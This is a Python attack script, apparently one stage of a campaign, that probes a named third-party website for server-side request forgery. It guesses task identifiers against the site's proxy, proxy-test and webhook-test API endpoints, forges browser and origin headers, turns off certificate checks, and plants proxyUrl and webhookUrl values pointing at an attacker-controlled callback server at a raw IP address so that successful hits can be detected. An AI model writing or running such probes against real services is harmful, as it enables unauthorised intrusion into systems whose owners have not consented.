#!/usr/bin/env python3
# phase 3: richguyone kvtgemeni with plausible taskId slugs -> SSRF via proxyUrl / webhookUrl
import json, time, urllib.request, urllib.error, urllib.parse, ssl

ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

def call(method, url, headers=None, body=None, timeout=25, maxb=8000):
    h = {"User-Agent": UA, "Accept": "*/*"}
    if headers: h.update(headers)
    data = None
    if body is not None:
        data = body.encode() if isinstance(body, str) else body
        h.setdefault("Content-Type", "application/json")
    req = urllib.request.Request(url, data=data, headers=h, method=method)
    t = time.time()
    try:
        r = urllib.request.urlopen(req, timeout=timeout, context=ctx)
        b = r.read(maxb); code = r.status
    except urllib.error.HTTPError as e:
        code = e.code
        try: b = e.read(maxb)
        except Exception: b = b""
    except Exception as e:
        return {"m": method, "u": url, "code": 0, "dt": round(time.time()-t, 2), "err": str(e)[:150]}
    return {"m": method, "u": url, "code": code, "dt": round(time.time()-t, 2), "len": len(b),
            "body": b[:700].decode("utf-8", "replace")}

def P(tag, r):
    print(tag, json.dumps(r, ensure_ascii=False)[:1000], flush=True)

RG = "https://richguyone.com"
RG_H = {"Origin": RG, "Referer": RG + "/"}
HUB = "http://176.53.158.34/api/x/ssrf-245614-%s"

TIDS = ["primary-vertex", "primary-azure", "e2gemeni", "e2azure", "vertex", "azure", "gemeni", "kvtgemeni",
        "vertex-gemini", "azure_gpt", "gemini", "gpt", "primary", "default", "main", "task1", "task_1",
        "vertex_gemini", "google", "kvt", "vt", "e2", "gem", "gemini-cli", "antigravity"]

for tid in TIDS:
    r = call("GET", RG + "/api/kvtgemeni/google/proxy?taskId=" + urllib.parse.quote(tid), RG_H)
    P("GET proxy tid=%s" % tid, r)
    if r.get("code") != 400 or "暂不支持" not in r.get("body", ""):
        print("HIT-TID", tid, r, flush=True)

for tid in TIDS[:12]:
    r = call("POST", RG + "/api/kvtgemeni/google/proxy-test", RG_H,
             json.dumps({"taskId": tid, "protocol": "http", "proxyUrl": HUB % ("pt-" + tid)}), timeout=25)
    P("PT tid=%s" % tid, r)
    if r.get("code") != 400 or "任务标识无效" not in r.get("body", ""):
        print("HIT-PT", tid, r, flush=True)

for tid in ["primary-vertex", "primary-azure", "e2gemeni", "e2azure", "vertex", "azure", "gemeni"]:
    r = call("POST", RG + "/api/kvtgemeni/google/webhook-test", RG_H,
             json.dumps({"taskId": tid, "platform": "telegram", "webhookUrl": HUB % ("wh-" + tid),
                         "chatId": "1", "secret": "", "keyword": ""}), timeout=25)
    P("WH tid=%s" % tid, r)
    if r.get("code") != 400 or "任务标识无效" not in r.get("body", ""):
        print("HIT-WH", tid, r, flush=True)

print("DONE-245614-P3", flush=True)
